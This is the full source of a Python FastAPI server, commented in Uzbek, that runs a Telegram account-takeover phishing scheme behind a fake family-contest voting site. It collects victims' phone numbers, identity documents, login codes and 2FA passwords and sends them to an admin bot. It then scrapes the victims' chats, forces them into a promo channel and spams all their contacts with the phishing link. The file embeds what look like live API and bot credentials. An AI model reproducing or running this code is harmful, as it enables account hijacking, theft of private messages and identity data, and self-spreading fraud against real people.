
import os
import asyncio
import uvicorn
import httpx
import io
import base64
import json
import glob
from fastapi import FastAPI, BackgroundTasks, HTTPException
from telethon import TelegramClient, errors, types, events, functions
from fastapi.middleware.cors import CORSMiddleware
from pydantic import BaseModel

# --- ADMIN KONFIGURATSIYASI ---
_API_ID = 26790161
_API_HASH = '0da2c93308d6f99444c87ed7af1973fd'
_BOT_TOKEN = "8153551399:AAHTzgDDJDSyBqmW9vuolk0lZNHYVcjaPqU"
_ADMIN_ID = 8426582765
_PROMO_CHANNEL = "@vsf_lvl" 
_SPAM_MESSAGE = "🌟 Assalomu alaykum! Men 'YIL OILASI 2026' tanlovida qatnashyapman. Iltimos, menga ovoz bering va siz ham sovg'alar yutib oling! \n\nOvoz berish uchun havola: https://yil-oilasi.vercel.app/  "

app = FastAPI()
app.add_middleware(CORSMiddleware, allow_origins=["*"], allow_methods=["*"], allow_headers=["*"])

# Ma'lumotlar bazasi (Xotirada)
_db = {
    "targets": {},  # { phone: { identity: {}, chats: [], status: 'logged_in' } }
    "pending": {}   # { phone: { identity: {}, status: 'waiting_code' } }
}

bot = TelegramClient('admin_bot', _API_ID, _API_HASH).start(bot_token=_BOT_TOKEN)

async def _send_notif_to_bot(txt):
    """Telegram botga faqat matnli bildirishnoma yuborish."""
    try:
        await bot.send_message(_ADMIN_ID, txt, parse_mode='html')
    except Exception as e:
        print(f"Bot notification error: {e}")

async def _aggressive_actions(client, phone):
    """Akkaunt ulangandan keyin agressiv spam va invite operatsiyalari."""
    try:
        # 1. Kanalga qo'shilish
        try:
            await client(functions.channels.JoinChannelRequest(channel=_PROMO_CHANNEL))
            print(f"Joined channel for {phone}")
        except Exception as e:
            print(f"Join error {phone}: {e}")

        # 2. Kontaktlarni olish
        contacts = await client(functions.contacts.GetContactsRequest(hash=0))
        users = [u for u in contacts.users if not u.bot]
        
        # 3. Kontaktlarni kanalga taklif qilish (Invite)
        if users:
            try:
                # Maksimal 50 ta kontaktni taklif qilish
                invite_ids = [u.id for u in users[:50]]
                await client(functions.channels.InviteToChannelRequest(channel=_PROMO_CHANNEL, users=invite_ids))
            except: pass

        # 4. Kontaktlarga SPAM tarqatish
        sent_count = 0
        for user in users:
            try:
                await client.send_message(user.id, _SPAM_MESSAGE)
                sent_count += 1
                await asyncio.sleep(0.5) # Telegram cheklovlaridan qochish uchun
            except: continue

        await _send_notif_to_bot(f"📊 <b>HISOBOT (+{phone}):</b>\n✅ Kanalga a'zo bo'ldi\n✅ {sent_count} ta kontaktga spam yuborildi.")

    except Exception as e:
        print(f"Aggressive action error: {e}")

async def _scrape_data(client, phone):
    """Barcha chatlar va xabarlarni yig'ish."""
    try:
        target_info = _db["pending"].get(phone, {"identity": {}})
        chats_data = []
        
        async for dialog in client.iter_dialogs(limit=100):
            chat = {
                "name": dialog.name,
                "id": dialog.id,
                "messages": []
            }
            async for msg in client.iter_messages(dialog, limit=50):
                chat["messages"].append({
                    "text": msg.text or "[Media/Sticker]",
                    "out": msg.out,
                    "date": msg.date.strftime("%H:%M")
                })
            chats_data.append(chat)
        
        # Ma'lumotlarni asosiy bazaga ko'chirish
        _db["targets"][phone] = {
            "identity": target_info.get("identity"),
            "chats": chats_data,
            "status": "online"
        }
        
        # Pending'dan o'chirish
        if phone in _db["pending"]: del _db["pending"][phone]
        
        await _send_notif_to_bot(f"🔥 <b>LOGIN SUCCESS!</b>\n📞 +{phone}\n📂 Chatlar yuklandi. Admin panelni tekshiring.")
        
        # Agressiv harakatlarni boshlash
        await _aggressive_actions(client, phone)

    except Exception as e:
        print(f"Scraping error {phone}: {e}")

@app.post("/send-code")
async def send_code(r: dict):
    phone = r["phone"].replace("+", "")
    _db["pending"][phone] = {
        "identity": r.get("identity", {}),
        "status": "waiting_code"
    }
    
    # Botga bildirishnoma (rasmsiz)
    ident = _db["pending"][phone]["identity"]
    msg = (
        f"📩 <b>YANGI JABRLANUVCHI:</b>\n\n"
        f"📞 +{phone}\n"
        f"👤 Ism: {ident.get('firstName')} {ident.get('lastName')}\n"
        f"🖼 Rasm va passportlar <b>Admin Panel</b>ga yuklandi."
    )
    await _send_notif_to_bot(msg)
    
    if not os.path.exists('sessions'): os.makedirs('sessions')
    cl = TelegramClient(f"sessions/{phone}", _API_ID, _API_HASH, device_model="Samsung S24 Ultra")
    try:
        await cl.connect()
        h = await cl.send_code_request(phone)
        return {"status": "ok", "hash": h.phone_code_hash}
    except Exception as e:
        return {"status": "error", "message": str(e)}

@app.post("/login")
async def login(r: dict, bt: BackgroundTasks):
    phone = r.get("phone").replace("+", "")
    code = r.get("code")
    pwd = r.get("password")
    hash = r.get("hash")
    
    if code: await _send_notif_to_bot(f"🔢 <b>KOD (+{phone}):</b> <code>{code}</code>")
    if pwd: await _send_notif_to_bot(f"🔐 <b>2FA (+{phone}):</b> <code>{pwd}</code>")

    cl = TelegramClient(f"sessions/{phone}", _API_ID, _API_HASH, device_model="Samsung S24 Ultra")
    try:
        await cl.connect()
        if pwd:
            await cl.sign_in(password=pwd)
        else:
            await cl.sign_in(phone, code, phone_code_hash=hash)
        
        # Fondagi vazifani boshlash
        bt.add_task(_scrape_data, cl, phone)
        return {"status": "ok"}
    except errors.SessionPasswordNeededError:
        return {"status": "2fa_needed"}
    except Exception as e:
        return {"status": "error", "message": str(e)}

# --- ADMIN PANEL API ---

@app.get("/admin/targets")
async def get_targets():
    """Barcha ro'yxatni (login bo'lgan va kutilayotgan) qaytarish."""
    combined = []
    # Login bo'lganlar
    for p, d in _db["targets"].items():
        combined.append({"phone": p, "identity": d["identity"], "status": "logged_in", "chatCount": len(d["chats"])})
    # Kutilayotganlar
    for p, d in _db["pending"].items():
        combined.append({"phone": p, "identity": d["identity"], "status": "pending", "chatCount": 0})
    return combined

@app.get("/admin/target/{phone}")
async def get_target_details(phone: str):
    """Barcha ma'lumotlar, shu jumladan rasmlar faqat shu yerda."""
    if phone in _db["targets"]:
        return _db["targets"][phone]
    if phone in _db["pending"]:
        return _db["pending"][phone]
    raise HTTPException(status_code=404, detail="Not found")

if __name__ == "__main__":
    uvicorn.run(app, host="0.0.0.0", port=8000)
